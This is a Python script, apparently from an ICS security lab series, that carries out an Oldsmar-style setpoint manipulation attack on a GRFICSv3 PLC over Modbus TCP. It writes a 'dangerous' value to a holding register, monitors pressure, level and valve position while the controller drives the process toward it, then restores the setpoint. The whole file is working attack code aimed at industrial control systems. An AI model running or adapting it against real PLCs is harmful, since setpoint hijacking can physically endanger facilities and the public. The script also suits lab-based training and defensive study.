#!/usr/bin/env python3
"""
oldsmar_setpoint.py - Oldsmar-style setpoint manipulation against GRFICSv3.

Demonstrates the setpoint-manipulation class (Oldsmar, 2021): change a setpoint
to a dangerous value, let the PLC's own control logic drive the process
toward the new target, then restore.

The key insight: moving a valve is vandalism (the controller fights back
in one scan cycle). Moving a *setpoint* is hijacking — the controller
obediently drives the process toward YOUR target.

WARNING: This script writes to a live PLC. Run only in your own lab.

Usage:
    python3 oldsmar_setpoint.py
    python3 oldsmar_setpoint.py --register 1025 --value 15400 --duration 30
    python3 oldsmar_setpoint.py --register 1026 --factor 0.5
"""
import argparse
import sys
import time

from pymodbus.client import ModbusTcpClient

PLC_IP = "192.168.95.2"
PORT = 502
FULL_SCALE = 65535

# Default target: HR 1025 (a_setpoint, %MW1 — confirmed writable in Part 13d)
DEFAULT_REG = 1025

MONITOR_REGS = {
    108: ("pressure", 3200, "kPa"),
    109: ("level", 100, "%"),
    106: ("valve_pos", 100, "%"),
}


def eng(raw: int, scale: float) -> float:
    return (raw / FULL_SCALE) * scale


def main():
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--target", default=PLC_IP, help="PLC IP")
    ap.add_argument("--register", type=int, default=DEFAULT_REG,
                    help="Holding register to attack (default: 1025)")
    ap.add_argument("--value", type=int, default=None,
                    help="Exact value to write (overrides --factor)")
    ap.add_argument("--factor", type=float, default=0.5,
                    help="Multiply current value by this factor (default: 0.5 = halve)")
    ap.add_argument("--duration", type=int, default=30,
                    help="Observation window in seconds (default: 30)")
    args = ap.parse_args()

    client = ModbusTcpClient(args.target, port=PORT, timeout=2)
    if not client.connect():
        print(f"[!] Cannot connect to {args.target}:{PORT}")
        return 1

    rr = client.read_holding_registers(address=args.register, count=1, slave=1)
    if rr.isError():
        print(f"[!] Cannot read HR {args.register}: {rr}")
        return 1
    original = rr.registers[0]
    print(f"[+] HR {args.register} original: {original}")

    if args.value is not None:
        attack_value = min(args.value, FULL_SCALE)
    else:
        attack_value = min(int(original * args.factor), FULL_SCALE)
    print(f"[+] Attack value: {attack_value} (factor={args.factor:.1f})")

    print(f"\n[+] BASELINE:")
    for addr, (name, scale, unit) in MONITOR_REGS.items():
        ir = client.read_input_registers(address=addr, count=1, slave=1)
        if not ir.isError():
            v = ir.registers[0]
            print(f"    IR {addr} ({name}): {v} = {eng(v, scale):.1f} {unit}")

    ts = time.strftime("%H:%M:%S")
    client.write_register(address=args.register, value=attack_value, slave=1)
    print(f"\n[!] ATTACK at {ts}: HR {args.register} = {original} -> {attack_value}")
    print(f"[+] Observing for {args.duration}s...\n")

    for i in range(args.duration):
        time.sleep(1)
        parts = [f"T+{i+1:2d}s"]
        for addr, (name, scale, unit) in MONITOR_REGS.items():
            ir = client.read_input_registers(address=addr, count=1, slave=1)
            if not ir.isError():
                v = ir.registers[0]
                parts.append(f"{name}={eng(v, scale):.1f}{unit}")
        print("    " + "  ".join(parts))

    client.write_register(address=args.register, value=original, slave=1)
    ts = time.strftime("%H:%M:%S")
    print(f"\n[+] RESTORED at {ts}: HR {args.register} = {original}")
    client.close()
    print("[+] Lab restored. Save your Wireshark PCAP as evidence.")
    return 0


if __name__ == "__main__":
    sys.exit(main())
